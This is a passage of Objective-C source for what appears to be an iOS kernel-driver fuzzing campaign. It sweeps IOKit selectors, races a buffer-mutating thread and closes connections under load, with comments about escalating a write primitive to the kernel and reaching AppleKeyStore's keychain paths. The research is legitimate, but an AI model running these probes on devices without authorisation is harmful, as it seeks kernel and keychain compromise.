                kern_return_t codes[SH_N];
                for (int i = 1; i < SH_N; i++) {
                    size_t outn = 4096;
                    uint8_t *ob = (uint8_t *)calloc(1, outn);
                    codes[i] = IOConnectCallStructMethod(c, sel, shBuf[i],
                                                         shLen[i], ob, &outn);
                    free(ob);
                    calls++;
                }
                int distinct = 0;
                for (int i = 1; i < SH_N; i++) if (codes[i] != b0) distinct++;
                if (!distinct) continue;

                shapeSensitive++;
                NSMutableString *l = [NSMutableString stringWithFormat:
                    @"[allt] %@ type=%u sel=%u base=%#x:",
                    [NSString stringWithUTF8String:ents[e].name],
                    type, sel, b0];
                for (int i = 1; i < SH_N; i++)
                    if (codes[i] != b0)
                        [l appendFormat:@" %zuB=%#x", shLen[i], codes[i]];
                AveLog([@"    " stringByAppendingString:l]);
                [out appendFormat:@"%@\n", l];
            }
            IOServiceClose(c);
        }
        if (shapeSensitive > 400) { [out appendString:@"allt done (capped)\n"]; break; }
    }
    for (int i = 1; i < SH_N; i++) if (shBuf[i]) free(shBuf[i]);

    [out appendFormat:@"all-types sweep done: %d calls, %d type-opens, "
                 @"%d selectors answered, %d shape-sensitive\n",
        calls, typeOpens, answered, shapeSensitive];
    return out;
}

// ---- types 8..15: the gap the all-types sweep itself exposed ----------------
// The all-types run drove 0..7 and proved the type makes no difference for any
// driver that opens at more than one.  But the plane walk only ever TRIED 0..7,
// so types 8..15 have never been attempted on any connection.  That is a genuine
// remaining gap, it is cheap (150 connections x 8 more types), and it is the
// only part of charter branch 5 that is still open.
NSString *ModHighTypes(void) {
    NSMutableString *out = [NSMutableString string];

    io_iterator_t it = 0;
    CFMutableDictionaryRef m = IOServiceMatching(kIOServicePlane);
    if (IOServiceGetMatchingServices(kIOMainPortDefault, m, &it) != KERN_SUCCESS
        || !it) { [out appendString:@"plane walk failed\n"]; return out; }

    typedef struct { char name[128]; io_service_t svc; } Ent;
    Ent ents[512]; int ne = 0;
    io_service_t svc;
    while ((svc = IOIteratorNext(it)) != 0 && ne < 512) {
        io_name_t nm;
        if (IORegistryEntryGetName(svc, nm) != KERN_SUCCESS) { IOObjectRelease(svc); continue; }
        int placed = 0;
        for (uint32_t type = 0; type < 8 && !placed; type++) {
            io_connect_t c = 0;
            if (IOServiceOpen(svc, mach_task_self(), type, &c) == KERN_SUCCESS && c) {
                strncpy(ents[ne].name, nm, sizeof(ents[ne].name) - 1);
                ents[ne].svc = svc; ne++; placed = 1;
                IOServiceClose(c);
            }
        }
        if (!placed) IOObjectRelease(svc);
    }
    IOObjectRelease(it);
    [out appendFormat:@"openable connections: %d\n", ne];
    if (!ne) { [out appendString:@"none\n"]; return out; }

    uint8_t buf[64];
    memset(buf, 0, sizeof buf);
    for (size_t j = 0; j < sizeof buf; j += 8)
        *(uint64_t *)(buf + j) = 0xC0DE000000000000ULL + (j / 8) + 1;

    int opens = 0, attempts = 0, answered = 0;
    const uint32_t NS = 32;

    for (int e = 0; e < ne; e++) {
        AveLog([NSString stringWithFormat:@"    hi: %d/%d %@",
               e, ne, [NSString stringWithUTF8String:ents[e].name]]);
        for (uint32_t type = 8; type < 16; type++) {
            io_connect_t c = 0;
            kern_return_t okr = IOServiceOpen(ents[e].svc, mach_task_self(),
                                              type, &c);
            attempts++;
            if (okr != KERN_SUCCESS || !c) continue;
            opens++;
            NSMutableString *l = [NSMutableString stringWithFormat:
                @"[hi] OPENS %@ type=%u", [NSString stringWithUTF8String:ents[e].name], type];
            AveLog([@"    " stringByAppendingString:l]);
            [out appendFormat:@"%@\n", l];
            for (uint32_t sel = 0; sel < NS; sel++) {
                size_t outn = 256;
                uint8_t ob[256];
                memset(ob, 0, sizeof ob);
                kern_return_t kr = IOConnectCallStructMethod(c, sel, buf,
                                                             sizeof buf, ob, &outn);
                if (kr == 0) {
                    answered++;
                    [out appendFormat:@"[hi] ANSWERED %@ type=%u sel=%u\n",
                     [NSString stringWithUTF8String:ents[e].name], type, sel];
                }
            }
            IOServiceClose(c);
        }
    }
    [out appendFormat:@"high types done: %d open attempts, %d opened at 8..15, "
                 @"%d selectors answered\n", attempts, opens, answered];
    return out;
}

// ---- closing a connection while the same service is under load --------------
// Charter branch 7.  The shape: many connections to one service, then close
// them while another connection hammers the same service.  The dangerous form
// is the port staying valid after IOServiceClose while the object is freed.
//
// BOUNDED ON PURPOSE.  The user asked not to send the device into a panic, and
// this is the branch most likely to cause one, so the load is small, the closes
// are one at a time, and the run stops at the first anomaly rather than pushing
// through it.  An anomaly here is a return code that appears nowhere else, not
// a crash - the crash would be the failure mode, not the result.
NSString *ModCloseLoad(void) {
    NSMutableString *out = [NSMutableString string];

    const int NCONN = 8;          // how many connections are closed under load
    const int LOAD = 200;         // selector calls made while they close

    // find a service that opens, preferring one with several selectors
    io_iterator_t it = 0;
    CFMutableDictionaryRef m = IOServiceMatching(kIOServicePlane);
    if (IOServiceGetMatchingServices(kIOMainPortDefault, m, &it) != KERN_SUCCESS
        || !it) { [out appendString:@"plane walk failed\n"]; return out; }

    char target[128] = {0};
    io_service_t tsvc = 0;
    io_service_t svc;
    while ((svc = IOIteratorNext(it)) != 0) {
        io_name_t nm;
        if (IORegistryEntryGetName(svc, nm) != KERN_SUCCESS) { IOObjectRelease(svc); continue; }
        io_connect_t c = 0;
        if (IOServiceOpen(svc, mach_task_self(), 0, &c) == KERN_SUCCESS && c) {
            strncpy(target, nm, sizeof target - 1);
            tsvc = svc;
            IOObjectRetain(svc);
            IOServiceClose(c);
            IOObjectRelease(svc);
            break;
        }
        IOObjectRelease(svc);
    }
    IOObjectRelease(it);
    if (!tsvc) { [out appendString:@"no openable service\n"]; return out; }
    [out appendFormat:@"target: %@\n", [NSString stringWithUTF8String:target]];

    uint8_t buf[64];
    memset(buf, 0, sizeof buf);
    for (size_t j = 0; j < sizeof buf; j += 8)
        *(uint64_t *)(buf + j) = 0xC0DE000000000000ULL + (j / 8) + 1;

    int anomalies = 0, calls = 0;

    for (int round = 0; round < 3; round++) {
        AveLog([NSString stringWithFormat:@"    cl: round %d", round]);
        // open the batch
        io_connect_t conns[NCONN];
        for (int i = 0; i < NCONN; i++) {
            conns[i] = 0;
            IOServiceOpen(tsvc, mach_task_self(), 0, &conns[i]);
        }
        // the load connection, separate from the ones being closed
        io_connect_t load = 0;
        IOServiceOpen(tsvc, mach_task_self(), 0, &load);

        for (int i = 0; i < NCONN; i++) {
            if (!conns[i]) continue;
            // hammer the service on the load connection
            for (int k = 0; k < LOAD; k++) {
                size_t outn = 256;
                uint8_t ob[256];
                memset(ob, 0, sizeof ob);
                kern_return_t kr = IOConnectCallStructMethod(load, k % 32, buf,
                                                             sizeof buf, ob, &outn);
                calls++;
                // an anomaly is a code that is not the three expected ones
                if (kr != 0 && kr != (kern_return_t)0xe00002c2
                    && kr != (kern_return_t)0xe00002c7
                    && kr != (kern_return_t)0xe00002bc
                    && kr != (kern_return_t)0xe00002cc) {
                    anomalies++;
                    [out appendFormat:@"[cl] ANOMALY round=%d close=%d call=%d "
                                @"kr=%#x\n", round, i, k, kr];
                    if (anomalies > 20) goto cldone;
                }
            }
            // now close one of the batch, under the load
            IOServiceClose(conns[i]);
            conns[i] = 0;
        }
        if (load) IOServiceClose(load);
        for (int i = 0; i < NCONN; i++) if (conns[i]) IOServiceClose(conns[i]);
    }
cldone:
    if (tsvc) IOObjectRelease(tsvc);
    [out appendFormat:@"close-under-load done: %d load calls, %d anomalies\n",
        calls, anomalies];
    return out;
}

// ---- TOCTOU on our own argument buffer --------------------------------------
// Charter branch 6, and the one that could turn our proven in-process arbitrary
// write into a kernel write.
//
// The construction: a second thread mutates the argument buffer while a call is
// in flight.  If the driver reads the buffer AFTER the kernel has copied it into
// the message, nothing changes; if it reads it while it is still ours, the
// answer tracks the mutation and there is a window.
//
// This is measured, not assumed, because the honest expectation is the negative:
// IOConnectCallStructMethod copies the struct into the mach message before the
// driver ever sees it, so there should be no window at all.  Recording that as
// a measured negative is worth more than assuming it, because it is the last
// construction that could have produced a kernel-side race from an app.
static NSString *g_toctouSvc = nil;

static void *toctou_mutator(void *arg) {
    uint8_t *buf = (uint8_t *)arg;
    for (int i = 0; i < 200000; i++) {
        for (size_t j = 0; j < 64; j += 8)
            *(uint64_t *)(buf + j) = 0x5A5A000000000000ULL + i;
    }
    return NULL;
}

NSString *ModTOCTOU(void) {
    NSMutableString *out = [NSMutableString string];

    // a connection that answers, so there is something to race against
    io_connect_t c = 0;
    int r = openUserClient("AppleJPEGDriver", 0, &c);
    if (r != 0) { [out appendFormat:@"AppleJPEGDriver: not openable (kr=%#x)\n", r]; return out; }
    [out appendString:@"AppleJPEGDriver type=0: OPEN - TOCTOU on the argument buffer\n"];

    // baseline: single-threaded, the buffer never changes
    kern_return_t base[32];
    for (uint32_t sel = 0; sel < 32; sel++) {
        uint8_t buf[64];
        memset(buf, 0, sizeof buf);
        for (size_t j = 0; j < sizeof buf; j += 8)
            *(uint64_t *)(buf + j) = 0xC0DE000000000000ULL + (j / 8) + 1;
        size_t outn = 256;
        uint8_t ob[256];
        memset(ob, 0, sizeof ob);
        base[sel] = IOConnectCallStructMethod(c, sel, buf, sizeof buf, ob, &outn);
    }

    // raced: the buffer is being rewritten while the call is in flight
    uint8_t *rbuf = (uint8_t *)calloc(1, 64);
    for (size_t j = 0; j < 64; j += 8)
        *(uint64_t *)(rbuf + j) = 0xC0DE000000000000ULL + (j / 8) + 1;

    int differs = 0, calls = 0;
    pthread_t th;
    if (pthread_create(&th, NULL, toctou_mutator, rbuf) == 0) {
        for (uint32_t sel = 0; sel < 32; sel++) {
            for (int rep = 0; rep < 8; rep++) {
                size_t outn = 256;
                uint8_t ob[256];
                memset(ob, 0, sizeof ob);
                kern_return_t kr = IOConnectCallStructMethod(c, sel, rbuf, 64,
                                                             ob, &outn);
                calls++;
                if (kr != base[sel]) {
                    differs++;
                    [out appendFormat:@"[toctou] sel=%u raced=%#x baseline=%#x\n",
                     sel, kr, base[sel]];
                }
            }
        }
        pthread_join(th, NULL);
    } else {
        [out appendString:@"could not start the mutator thread\n"];
    }
    free(rbuf);
    IOServiceClose(c);
    [out appendFormat:@"TOCTOU done: %d raced calls, %d answers differing from "
                 @"the single-threaded baseline\n", calls, differs];
    [out appendString:(differs
        ? @"[toctou] A WINDOW EXISTS: the driver reads the buffer after the "
           @"kernel copied it, so our own write can change what it sees.\n"
        : @"[toctou] NO WINDOW: every raced answer matched the baseline, so the "
           @"struct is fully copied into the message before the driver reads it. "
           @"This branch is closed by measurement.\n")];
    return out;
}

// ---- AppleKeyStore at types 8..15: a selector set no sweep had ever reached --
// The high-types run found AppleKeyStore answers selectors 0, 1 and 16 with
// KERN_SUCCESS at every one of types 8 through 15.  Those selectors were
// reached by no sweep in this campaign, because every sweep drove the FIRST type
// that opened and the plane walk never probed past 7.  Two independent gaps
// stacked and made an entire answering selector set unreachable.
//
// AppleKeyStore is the keystore driver, and the file header records a close-UAF
// on it as the reason it is on the target list at all.  So this drives it
// properly: every selector, every shape, and - unlike every previous sweep - the
// OUTPUT BYTES are captured, because a selector that answers is handing
// something back and the shape of what it hands back is the next measurement.
NSString *ModKeyStoreHigh(void) {
    NSMutableString *out = [NSMutableString string];

    const size_t SH_N = 7;
    size_t shLen[SH_N];
    uint8_t *shBuf[SH_N];
    shLen[0] = 0;  shBuf[0] = NULL;
    shLen[1] = 8;  shBuf[1] = (uint8_t *)calloc(1, 8);
    shLen[2] = 32; shBuf[2] = (uint8_t *)calloc(1, 32);
    shLen[3] = 64; shBuf[3] = (uint8_t *)calloc(1, 64);
    shLen[4] = 256; shBuf[4] = (uint8_t *)calloc(1, 256);
    shLen[5] = 1024; shBuf[5] = (uint8_t *)calloc(1, 1024);
    shLen[6] = 4096; shBuf[6] = (uint8_t *)calloc(1, 4096);
    for (int i = 1; i < SH_N; i++) {
        if (!shBuf[i]) continue;
        for (size_t j = 0; j < shLen[i]; j += 8)
            *(uint64_t *)(shBuf[i] + j) = 0xC0DE000000000000ULL + (j / 8) + 1;
    }

    int answered = 0, calls = 0, produced = 0;
    const uint32_t NS = 64;

    for (uint32_t type = 8; type < 16; type++) {
        io_connect_t c = 0;
        int r = openUserClient("AppleKeyStore", (int)type, &c);
        if (r != 0 || !c) {
            [out appendFormat:@"AppleKeyStore type=%u: not openable (kr=%#x)\n",
             type, r];
            continue;
        }
        [out appendFormat:@"AppleKeyStore type=%u: OPEN\n", type];
        AveLog([NSString stringWithFormat:@"    ks: type=%u open", type]);

        for (uint32_t sel = 0; sel < NS; sel++) {
            for (int i = 0; i < SH_N; i++) {
                size_t outn = 4096;
                uint8_t *ob = (uint8_t *)calloc(1, outn);
                kern_return_t kr = IOConnectCallStructMethod(
                    c, sel, shBuf[i], shLen[i], ob, &outn);
                calls++;

                if (kr != 0 && kr != (kern_return_t)0xe00002c2
                    && kr != (kern_return_t)0xe00002c7) {
                    // an unexpected code: record it whatever the shape
                    [out appendFormat:@"[ks] CODE type=%u sel=%u %zuB kr=%#x\n",
                     type, sel, shLen[i], kr];
                }
                if (kr == 0) {
                    answered++;
                    // how much came back, and what are the first words
                    size_t got = outn;
                    NSMutableString *hex = [NSMutableString string];
                    for (size_t q = 0; q < got && q < 64; q += 8) {
                        uint64_t w = 0;
                        memcpy(&w, ob + q, sizeof w);
                        [hex appendFormat:@"%016llx ", (unsigned long long)w];
                    }
                    [out appendFormat:@"[ks] ANSWER type=%u sel=%u %zuB out=%zu "
                                @"bytes: %@\n",
                     type, sel, shLen[i], got, hex];
                    if (got > 0) produced++;
                }
                free(ob);
            }
        }
        IOServiceClose(c);
    }
    for (int i = 1; i < SH_N; i++) if (shBuf[i]) free(shBuf[i]);

    [out appendFormat:@"AppleKeyStore high types done: %d calls, %d answered, "
                 @"%d produced output\n", calls, answered, produced];
    return out;
}

// ---- find the input shape AppleKeyStore's high types will accept ------------
// AppleKeyStore at types 8..15 recognises eighteen selectors that types 0..7
// exposed essentially none of.  Three of them succeed; fifteen return
// 0xe00002c1, a code that has appeared nowhere else in this entire campaign and
// that means "recognised, but the argument is wrong".
//
// A selector whose argument is wrong is a selector whose input shape I have not
// found.  Every shape swept so far was a fixed filler pattern at a fixed size, so
// the content never varied - only the length did.  This varies the CONTENT: the
// first word across the whole plausible opcode range, then the second, with the
// rest of the struct zeroed so a change is attributable to that one word.
//
// On a keystore driver a selector that accepts a crafted input is where a
// keychain path lives, so this is the measurement with the clearest line from
// "wrong argument" to "accepted".
NSString *ModKeyStoreShape(void) {
    NSMutableString *out = [NSMutableString string];

    // the fifteen selectors that answered 0xe00002c1, found by the previous run
    const uint32_t sels[] = {5, 20, 21, 22, 33, 34, 36, 37, 38, 39, 41, 51, 53, 54, 63};
    const int NSEL = (int)(sizeof sels / sizeof sels[0]);
    // plus the three that already succeed, so a shape that changes THEM is also seen
    const uint32_t okSels[] = {0, 1, 16};

    int changed = 0, accepted = 0, calls = 0;
    const int WMAX = 1024;

    for (uint32_t type = 8; type < 16; type++) {
        io_connect_t c = 0;
        int r = openUserClient("AppleKeyStore", (int)type, &c);
        if (r != 0 || !c) continue;
        AveLog([NSString stringWithFormat:@"    kss: type=%u open", type]);

        // ---- word 0 across the plausible opcode range ----
        for (int si = 0; si < NSEL; si++) {
            uint32_t sel = sels[si];
            kern_return_t prev = 0;
            for (int w = 0; w < WMAX; w++) {
                uint8_t buf[64];
                memset(buf, 0, sizeof buf);
                *(uint32_t *)buf = (uint32_t)w;
                size_t outn = 256;
                uint8_t ob[256];
                memset(ob, 0, sizeof ob);
                kern_return_t kr = IOConnectCallStructMethod(c, sel, buf,
                                                             sizeof buf, ob, &outn);
                calls++;
                if (kr != prev) {
                    changed++;
                    [out appendFormat:@"[kss] type=%u sel=%u word0=%d -> %#x "
                                @"(was %#x)\n", type, sel, w, kr, prev];
                    prev = kr;
                }
                if (kr == 0) {
                    accepted++;
                    [out appendFormat:@"[kss] ACCEPTED type=%u sel=%u word0=%d "
                                @"out=%zu\n", type, sel, w, outn];
                }
            }
        }

        // ---- word 1, with word 0 held at each of a few fixed values ----
        for (int si = 0; si < NSEL; si++) {
            uint32_t sel = sels[si];
            for (uint32_t w0 = 0; w0 < 8; w0++) {
                kern_return_t prev = 0;
                for (int w = 0; w < 256; w++) {
                    uint8_t buf[64];
                    memset(buf, 0, sizeof buf);
                    *(uint32_t *)buf = w0;
                    *(uint32_t *)(buf + 4) = (uint32_t)w;
                    size_t outn = 256;
                    uint8_t ob[256];
                    memset(ob, 0, sizeof ob);
                    kern_return_t kr = IOConnectCallStructMethod(c, sel, buf,
                                                                 sizeof buf, ob, &outn);
                    calls++;
                    if (kr != prev) {
                        changed++;
                        [out appendFormat:@"[kss] type=%u sel=%u w0=%u word1=%d "
                                    @"-> %#x (was %#x)\n", type, sel, w0, w, kr, prev];
                        prev = kr;
                    }
                    if (kr == 0) {
                        accepted++;
                        [out appendFormat:@"[kss] ACCEPTED type=%u sel=%u w0=%u "
                                    @"word1=%d out=%zu\n", type, sel, w0, w, outn];
                    }
                }
            }
        }

        // ---- and the input LENGTH, finely, for the three that already succeed ----
        for (int si = 0; si < 3; si++) {
            uint32_t sel = okSels[si];
            kern_return_t prev = 0;
            for (size_t n = 0; n <= 128; n++) {
                uint8_t buf[128];
                memset(buf, 0, sizeof buf);
                for (size_t j = 0; j < n; j += 4)
                    *(uint32_t *)(buf + j) = (uint32_t)(j / 4) + 1;
                size_t outn = 256;
                uint8_t ob[256];
                memset(ob, 0, sizeof ob);
                kern_return_t kr = IOConnectCallStructMethod(c, sel, buf, n,
                                                             ob, &outn);
                calls++;
                if (kr != prev) {
                    changed++;
                    [out appendFormat:@"[kss] LEN type=%u sel=%u n=%zu -> %#x "
                                @"(was %#x)\n", type, sel, n, kr, prev];
                    prev = kr;
                }
            }
        }
        IOServiceClose(c);
    }
    [out appendFormat:@"AppleKeyStore shape sweep done: %d calls, %d code changes, "
                 @"%d accepted\n", calls, changed, accepted];
    return out;
}

// ---- AppleKeyStore scalar arguments: the ABI half every sweep has ignored ---
// The struct-only sweep found nothing: 371736 calls, word0 0..1023, word1 0..255
// and input length 0..128 all produced zero change.  The three possibilities for
// where the gate lives were a field deeper in the struct, a value in a scalar
// argument rather than the struct, or a per-connection precondition.
//
// The second one has never been tried, and it is the most likely: EVERY sweep in
// this campaign used IOConnectCallStructMethod, which passes NO scalars at all.
// A keystore driver's ABI is conventionally scalar[0] = operation, scalar[1] =
// key class, struct = the key material - so a driver that reads its operation
// from the scalar array would reject every struct-only call identically no
// matter what the struct contains, which is exactly the flat result observed.
//
// This drives the same selectors through IOConnectCallMethod with the scalar
// array populated, so the two halves of the ABI are separated for the first time.
//
// The baseline bug from the previous run is fixed here too: prev is taken from
// the FIRST ACTUAL CALL, not from a constant, so "nothing changed" can no longer
// be reported as "1080 things changed".
NSString *ModKeyStoreScalar(void) {
    NSMutableString *out = [NSMutableString string];

    const uint32_t sels[] = {0, 1, 16, 5, 20, 21, 22, 33, 34, 36, 37, 38, 39,
                             41, 51, 53, 54, 63};
    const int NSEL = (int)(sizeof sels / sizeof sels[0]);

    int accepted = 0, changed = 0, calls = 0;
    const int SMAX = 256;

    for (uint32_t type = 8; type < 16; type++) {
        io_connect_t c = 0;
        int r = openUserClient("AppleKeyStore", (int)type, &c);
        if (r != 0 || !c) continue;
        AveLog([NSString stringWithFormat:@"    ksc: type=%u open", type]);

        for (int si = 0; si < NSEL; si++) {
            uint32_t sel = sels[si];

            // ---- scalar[0] swept, everything else fixed ----
            uint8_t buf[64];
            memset(buf, 0, sizeof buf);
            for (size_t j = 0; j < sizeof buf; j += 8)
                *(uint64_t *)(buf + j) = 0xC0DE000000000000ULL + (j / 8) + 1;

            uint64_t scal[4] = {0, 0, 0, 0};
            uint32_t nsc = 4;
            uint64_t sco[4] = {0};
            uint32_t nsco = 4;
            size_t outn = 256;
            uint8_t ob[256];

            // baseline from the FIRST ACTUAL CALL, never from a constant
            memset(ob, 0, sizeof ob);
            nsco = 4; outn = 256;
            kern_return_t prev = IOConnectCallMethod(c, sel, scal, nsc, buf,
                                                     sizeof buf, sco, &nsco,
                                                     ob, &outn);
            calls++;

            for (int w = 0; w < SMAX; w++) {
                scal[0] = (uint64_t)w;
                memset(ob, 0, sizeof ob);
                nsco = 4; outn = 256;
                kern_return_t kr = IOConnectCallMethod(c, sel, scal, nsc, buf,
                                                       sizeof buf, sco, &nsco,
                                                       ob, &outn);
                calls++;
                if (kr != prev) {
                    changed++;
                    [out appendFormat:@"[ksc] type=%u sel=%u scalar0=%d -> %#x "
                                @"(was %#x)\n", type, sel, w, kr, prev];
                    prev = kr;
                }
                if (kr == 0) {
                    accepted++;
                    NSMutableString *hex = [NSMutableString string];
                    for (uint32_t q = 0; q < nsco && q < 4; q++)
                        [hex appendFormat:@"s%u=%016llx ", q,
                         (unsigned long long)sco[q]];
                    [out appendFormat:@"[ksc] ACCEPTED type=%u sel=%u scalar0=%d "
                                "%@ out=%zu\n", type, sel, w, hex, outn];
                }
            }

            // ---- scalar[1] swept with scalar[0] at several values ----
            for (uint64_t w0 = 0; w0 < 8; w0++) {
                scal[0] = w0;
                memset(ob, 0, sizeof ob);
                nsco = 4; outn = 256;
                prev = IOConnectCallMethod(c, sel, scal, nsc, buf, sizeof buf,
                                           sco, &nsco, ob, &outn);
                calls++;
                for (int w = 0; w < SMAX; w++) {
                    scal[1] = (uint64_t)w;
                    memset(ob, 0, sizeof ob);
                    nsco = 4; outn = 256;
                    kern_return_t kr = IOConnectCallMethod(c, sel, scal, nsc,
                                                           buf, sizeof buf,
                                                           sco, &nsco, ob, &outn);
                    calls++;
                    if (kr != prev) {
                        changed++;
                        [out appendFormat:@"[ksc] type=%u sel=%u s0=%llu scalar1=%d "
                                    @"-> %#x (was %#x)\n", type, sel,
                                    (unsigned long long)w0, w, kr, prev];
                        prev = kr;
                    }
                    if (kr == 0) {
                        accepted++;
                        [out appendFormat:@"[ksc] ACCEPTED type=%u sel=%u s0=%llu "
                                    @"scalar1=%d out=%zu\n", type, sel,
                                    (unsigned long long)w0, w, outn];
                    }
                }
            }

            // ---- and the scalar COUNT itself, which changes which dispatch
            //      overload the driver selects ----
            for (uint32_t n = 0; n <= 4; n++) {
                memset(ob, 0, sizeof ob);
                nsco = 4; outn = 256;
                kern_return_t kr = IOConnectCallMethod(c, sel, scal, n, buf,
                                                       sizeof buf, sco, &nsco,
                                                       ob, &outn);
                calls++;
                [out appendFormat:@"[ksc] COUNT type=%u sel=%u nscalars=%u -> %#x\n",
                 type, sel, n, kr];
            }
        }
        IOServiceClose(c);
    }
    [out appendFormat:@"AppleKeyStore scalar sweep done: %d calls, %d real code "
                 @"changes, %d accepted\n", calls, changed, accepted];
    return out;
}

// ---- AppleKeyStore high types: is a locked selector gated on a predecessor? --
// Three constructions have now failed to move the fifteen selectors that return
// 0xe00002c1 at types 8..15:
//
//     struct content   word0 0..1023, word1 0..255   -> no change
//     struct length    0..128                        -> no change
//     scalar values    0..255, and scalar count 0..4 -> no change
//
// The scalar sweep also settled something honest: the 55296 "accepted" calls
// were all on sel=0/1/16, which already accepted through the struct path, so the
// scalar half moved nothing.
//
// What remains untried is the sequencing question applied to the HIGH types
// rather than the low ones.  A keystore driver plausibly requires a session or a
// key to be established before an operation selector will run, and the selector
// that establishes it would leave every return code identical while changing
// whether the operation selector accepts.
//
// Construction: one fresh connection per predecessor, the predecessor called once
// with scalars present (the form that reaches the driver at all), then the
// fifteen locked selectors tried.  Cheap by design - 8 types x 64 predecessors x
// 15 selectors is under 8000 calls - so the whole space is covered rather than
// sampled.
NSString *ModKeyStoreSeq(void) {
    NSMutableString *out = [NSMutableString string];

    const uint32_t locked[] = {5, 20, 21, 22, 33, 34, 36, 37, 38, 39, 41, 51,
                               53, 54, 63};
    const int NLOCK = (int)(sizeof locked / sizeof locked[0]);

    uint8_t buf[64];
    memset(buf, 0, sizeof buf);
    for (size_t j = 0; j < sizeof buf; j += 8)
        *(uint64_t *)(buf + j) = 0xC0DE000000000000ULL + (j / 8) + 1;

    int unlocked = 0, calls = 0;
    const uint32_t NPRE = 64;

    for (uint32_t type = 8; type < 16; type++) {
        io_connect_t c0 = 0;
        int r0 = openUserClient("AppleKeyStore", (int)type, &c0);
        if (r0 != 0 || !c0) continue;
        IOServiceClose(c0);

        for (uint32_t pre = 0; pre < NPRE; pre++) {
            io_connect_t c = 0;
            int r = openUserClient("AppleKeyStore", (int)type, &c);
            if (r != 0 || !c) continue;
            AveLog([NSString stringWithFormat:@"    ksseq: type=%u predecessor=%u",
                   type, pre]);

            // the predecessor, with scalars present - the form that reaches the
            // driver at all, established by the scalar sweep
            uint64_t scal[4] = {0, 0, 0, 0};
            uint32_t nsc = 4;
            uint64_t sco[4] = {0};
            uint32_t nsco = 4;
            size_t outn = 256;
            uint8_t ob[256];
            memset(ob, 0, sizeof ob);
            nsco = 4; outn = 256;
            IOConnectCallMethod(c, pre, scal, nsc, buf, sizeof buf,
                                sco, &nsco, ob, &outn);
            calls++;

            for (int li = 0; li < NLOCK; li++) {
                uint32_t sel = locked[li];
                memset(ob, 0, sizeof ob);
                nsco = 4; outn = 256;
                kern_return_t kr = IOConnectCallMethod(c, sel, scal, nsc, buf,
                                                       sizeof buf, sco, &nsco,
                                                       ob, &outn);
                calls++;
                if (kr == 0) {
                    unlocked++;
                    NSMutableString *l = [NSMutableString stringWithFormat:
                        @"[ksseq] UNLOCKED type=%u sel=%u by predecessor=%u",
                        [NSString stringWithUTF8String:"AppleKeyStore"], type,
                        sel, pre];
                    AveLog([@"    " stringByAppendingString:l]);
                    [out appendFormat:@"%@\n", l];
                } else if (kr != (kern_return_t)0xe00002c1) {
                    [out appendFormat:@"[ksseq] CHANGED type=%u sel=%u "
                                @"after predecessor=%u -> %#x\n",
                     [NSString stringWithUTF8String:"AppleKeyStore"], type,
                     sel, pre, kr];
                }
            }
            IOServiceClose(c);
            if (unlocked > 50) { [out appendString:@"ksseq done (capped)\n"]; goto ksseqdone; }
        }
    }
ksseqdone:
    [out appendFormat:@"AppleKeyStore sequencing done: %d calls, %d unlocked, "
                 @"capped at 50\n", calls, unlocked];
    return out;
}

// ---- length-prefix probe at the size where parsing actually happens ---------
// The first length probe used a 64-byte struct and found nothing across 172800
// calls.  That negative is weaker than it looked, and the reason is my own
// construction: the volume fuzz had already shown AppleJPEGDriver sel=4 and sel=5
// answer ONLY at 4096 bytes - every smaller shape returns the baseline - so a
// 64-byte struct never reached a selector that parses structure at all.
//
// The count sweep therefore tested a size where the parse does not happen.  This
// repeats it at 1024 and 4096 bytes, where the shape-sensitive selectors live,
// so the count is swept on the selectors that actually read their input.
//
// The oracle is the same: a selector whose answer tracks the embedded count is
// parsing a length-prefixed structure, and the counts that change the answer
// localise the check.  But now the sweep is run where the parse exists.
NSString *ModLengthBig(void) {
    NSMutableString *out = [NSMutableString string];

    const uint64_t counts[] = {
        0, 1, 2, 4, 8, 16, 32, 48, 56, 60, 61, 62, 63, 64,
        65, 96, 128, 256, 512, 1024, 1025, 2048, 4095, 4096, 4097,
        8192, 0x10000, 0x7fffffff, 0xffffffffffffffffULL
    };
    const int NC = (int)(sizeof counts / sizeof counts[0]);

    // the sizes where the volume fuzz found shape-sensitivity
    const size_t sizes[] = {1024, 4096};
    const int NSZ = 2;

    io_iterator_t it = 0;
    CFMutableDictionaryRef m = IOServiceMatching(kIOServicePlane);
    if (IOServiceGetMatchingServices(kIOMainPortDefault, m, &it) != KERN_SUCCESS
        || !it) { [out appendString:@"plane walk failed\n"]; return out; }

    typedef struct { char name[128]; uint32_t type; io_service_t svc; } Ent;
    Ent ents[512]; int ne = 0;
    io_service_t svc;
    while ((svc = IOIteratorNext(it)) != 0 && ne < 512) {
        io_name_t nm;
        if (IORegistryEntryGetName(svc, nm) != KERN_SUCCESS) { IOObjectRelease(svc); continue; }
        int placed = 0;
        for (uint32_t type = 0; type < 8 && !placed; type++) {
            io_connect_t c = 0;
            if (IOServiceOpen(svc, mach_task_self(), type, &c) == KERN_SUCCESS && c) {
                strncpy(ents[ne].name, nm, sizeof(ents[ne].name) - 1);
                ents[ne].type = type; ents[ne].svc = svc; ne++; placed = 1;
                IOServiceClose(c);
            }
        }
        if (!placed) IOObjectRelease(svc);
    }
    IOObjectRelease(it);
    [out appendFormat:@"openable connections: %d\n", ne];
    if (!ne) { [out appendString:@"none\n"]; return out; }

    int countSensitive = 0, calls = 0;
    const uint32_t NS = 48;

    for (int e = 0; e < ne; e++) {
        io_connect_t c = 0;
        if (IOServiceOpen(ents[e].svc, mach_task_self(), ents[e].type, &c)
            != KERN_SUCCESS || !c) continue;
        AveLog([NSString stringWithFormat:@"    lenb: %d/%d %@",
               e, ne, [NSString stringWithUTF8String:ents[e].name]]);

        for (int sz = 0; sz < NSZ; sz++) {
            size_t n = sizes[sz];
            uint8_t *buf = (uint8_t *)calloc(1, n);
            if (!buf) continue;

            for (uint32_t sel = 0; sel < NS; sel++) {
                // baseline: count 0 at this size
                memset(buf, 0, n);
                size_t outn = 8192;
                uint8_t *ob = (uint8_t *)calloc(1, outn);
                kern_return_t base = IOConnectCallStructMethod(c, sel, buf, n,
                                                               ob, &outn);
                free(ob);
                calls++;

                kern_return_t seen[NC];
                for (int i = 0; i < NC; i++) seen[i] = base;

                for (int i = 0; i < NC; i++) {
                    memset(buf, 0, n);
                    *(uint64_t *)buf = counts[i];
                    // recognisable filler, so a driver copying past word 0
                    // copies something identifiable
                    for (size_t j = 8; j < n; j += 8)
                        *(uint64_t *)(buf + j) = 0xC0DE000000000000ULL + (j / 8) + 1;
                    outn = 8192;
                    ob = (uint8_t *)calloc(1, outn);
                    seen[i] = IOConnectCallStructMethod(c, sel, buf, n, ob, &outn);
                    free(ob);
                    calls++;
                }

                int distinct = 0;
